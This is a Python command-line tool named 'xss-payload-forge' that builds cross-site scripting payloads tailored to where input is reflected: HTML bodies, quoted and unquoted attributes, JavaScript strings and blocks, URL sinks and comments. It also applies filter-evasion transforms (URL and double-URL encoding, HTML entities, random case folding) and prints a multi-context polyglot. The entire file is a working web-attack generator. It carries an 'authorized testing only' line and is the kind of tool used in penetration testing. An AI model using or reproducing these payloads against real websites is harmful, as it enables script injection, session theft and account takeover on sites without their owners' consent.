#!/usr/bin/env python3
# xss-payload-forge
#
# Generates XSS payloads that actually fit the context the input lands in.
# Where your marker comes back decides what you need: breaking out of a
# double-quoted attribute is a different payload from breaking out of a JS
# string or sitting in an href. So you tell it the context (or ask for all of
# them) and it builds payloads that break out of exactly that.
#
# It only prints strings. It never sends anything anywhere.

import argparse
import json
import random
import re
import string
import sys
from urllib.parse import quote

CONTEXTS = ("html", "attr_double", "attr_single", "attr_unquoted",
            "js_string_double", "js_string_single", "js_block", "url", "comment")

CONTEXT_HELP = {
    "html": "between tags, e.g. <div>HERE</div>",
    "attr_double": 'inside a double-quoted attribute, e.g. value="HERE"',
    "attr_single": "inside a single-quoted attribute, e.g. value='HERE'",
    "attr_unquoted": "inside an unquoted attribute, e.g. value=HERE",
    "js_string_double": 'inside a double-quoted JS string, e.g. var x="HERE"',
    "js_string_single": "inside a single-quoted JS string, e.g. var x='HERE'",
    "js_block": "inside a <script> block but not in a string",
    "url": "in a URL sink, e.g. href=\"HERE\"",
    "comment": "inside an HTML comment, <!-- HERE -->",
}


def marker(n=5):
    return "x" + "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def call(m):
    # the thing that proves execution; swap for your own if alert is filtered
    return "alert('%s')" % m


def payloads_for(ctx, m):
    """Return (payload, note) pairs that escape `ctx` and run `call(m)`."""
    c = call(m)
    out = []

    if ctx == "html":
        out += [
            ("<svg onload=%s>" % c, "svg onload, shortest reliable one"),
            ("<img src=x onerror=%s>" % c, "img onerror, works when svg is stripped"),
            ("<script>%s</script>" % c, "only if script tags survive"),
            ("<details open ontoggle=%s>" % c, "handler that fires without interaction"),
        ]
    elif ctx == "attr_double":
        out += [
            ('"><svg onload=%s>' % c, "close the attribute and the tag, then inject"),
            ('" onmouseover="%s' % c, "stay in the tag, add an event handler"),
            ('" autofocus onfocus="%s' % c, "fires on load, no user action"),
        ]
    elif ctx == "attr_single":
        out += [
            ("'><svg onload=%s>" % c, "close the attribute and the tag, then inject"),
            ("' onmouseover='%s" % c, "stay in the tag, add an event handler"),
            ("' autofocus onfocus='%s" % c, "fires on load, no user action"),
        ]
    elif ctx == "attr_unquoted":
        out += [
            (" onmouseover=%s " % c, "no quote to close, just add a handler"),
            ("><svg onload=%s>" % c, "if > is allowed, break the tag"),
        ]
    elif ctx == "js_string_double":
        out += [
            ('";%s;//' % c, "close the string, run, comment out the rest"),
            ('"-%s-"' % c, "keep the expression valid with subtraction"),
            ('</script><svg onload=%s>' % c, "break out of the script element entirely"),
        ]
    elif ctx == "js_string_single":
        out += [
            ("';%s;//" % c, "close the string, run, comment out the rest"),
            ("'-%s-'" % c, "keep the expression valid with subtraction"),
            ("</script><svg onload=%s>" % c, "break out of the script element entirely"),
        ]
    elif ctx == "js_block":
        out += [
            ("%s" % c, "already in script, just run"),
            ("}%s{" % c, "if you landed inside a block"),
            ("</script><svg onload=%s>" % c, "or leave the script context"),
        ]
    elif ctx == "url":
        out += [
            ("javascript:%s" % c, "javascript: URI in an href/src sink"),
            ("data:text/html,<svg onload=%s>" % c, "data: URI where it is allowed"),
        ]
    elif ctx == "comment":
        out += [
            ("--><svg onload=%s>" % c, "close the comment first"),
        ]
    return out


# --- transforms you can layer on (all reversible / valid, no fake tricks) ---
def enc_url(s):
    return quote(s, safe="")


def enc_url_double(s):
    return quote(quote(s, safe=""), safe="")


def enc_html_entities(s):
    # numeric entities survive in most HTML attribute contexts
    return "".join("&#x%x;" % ord(ch) if ch in "<>\"'&=/" else ch for ch in s)


# HTML tag and attribute names are case-insensitive; JS identifiers (alert) are
# NOT, so only fold the case of these known structural tokens and leave code and
# the marker alone - otherwise you ship a payload that no longer runs.
_CASE_TOKENS = ("svg", "img", "script", "iframe", "details", "body", "onload",
                "onerror", "onmouseover", "onfocus", "autofocus", "ontoggle",
                "src", "open")


def _fold(word):
    return "".join(ch.upper() if random.random() < 0.5 else ch.lower() for ch in word)


def mix_case(s):
    def repl(mobj):
        return _fold(mobj.group(0))
    pattern = r"(?<![A-Za-z])(%s)(?![A-Za-z])" % "|".join(_CASE_TOKENS)
    return re.sub(pattern, repl, s)


TRANSFORMS = {
    "url": enc_url,
    "double-url": enc_url_double,
    "html-entities": enc_html_entities,
    "mixed-case": mix_case,
}

# One payload that tries to survive several contexts at once. Handy as a first
# shot before you know where the reflection lands.
def polyglot(m):
    c = call(m)
    return ("jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */on%s=%s )//"
            % ("mouseover", c))


def generate(contexts, m, transforms):
    items = []
    for ctx in contexts:
        for payload, note in payloads_for(ctx, m):
            items.append({"context": ctx, "payload": payload, "note": note,
                          "transform": None})
            for tname in transforms:
                items.append({"context": ctx, "payload": TRANSFORMS[tname](payload),
                              "note": note, "transform": tname})
    return items


def main(argv=None):
    ap = argparse.ArgumentParser(
        description="Build context-aware XSS payloads (generator only - sends nothing).")
    ap.add_argument("-c", "--context", action="append", choices=CONTEXTS + ("all",),
                    help="where the input is reflected (repeatable; default: all)")
    ap.add_argument("-t", "--transform", action="append", choices=tuple(TRANSFORMS),
                    help="also emit this encoding/obfuscation (repeatable)")
    ap.add_argument("-m", "--marker", help="fixed marker instead of a random one "
                                           "(so you can grep the reflection)")
    ap.add_argument("--polyglot", action="store_true", help="just print one polyglot")
    ap.add_argument("--list-contexts", action="store_true", help="explain the contexts")
    ap.add_argument("--json", action="store_true", help="JSON output")
    ap.add_argument("--seed", type=int, help="seed the RNG for reproducible output")
    args = ap.parse_args(argv)

    if args.list_contexts:
        for name in CONTEXTS:
            print("%-18s %s" % (name, CONTEXT_HELP[name]))
        return 0

    if args.seed is not None:
        random.seed(args.seed)
    m = args.marker or marker()

    if args.polyglot:
        print(polyglot(m))
        return 0

    chosen = args.context or ["all"]
    contexts = CONTEXTS if "all" in chosen else tuple(dict.fromkeys(chosen))
    items = generate(contexts, m, args.transform or [])

    if args.json:
        print(json.dumps({"marker": m, "payloads": items}, indent=2, ensure_ascii=False))
    else:
        print("# marker: %s  (look for it in the response to find the sink)\n" % m)
        last = None
        for it in items:
            if it["context"] != last:
                print("## %s - %s" % (it["context"], CONTEXT_HELP[it["context"]]))
                last = it["context"]
            tag = "" if not it["transform"] else "  [%s]" % it["transform"]
            print("%s%s" % (it["payload"], tag))
        print("\n# %d payload(s). Authorized testing only." % len(items))
    return 0


if __name__ == "__main__":
    sys.exit(main())
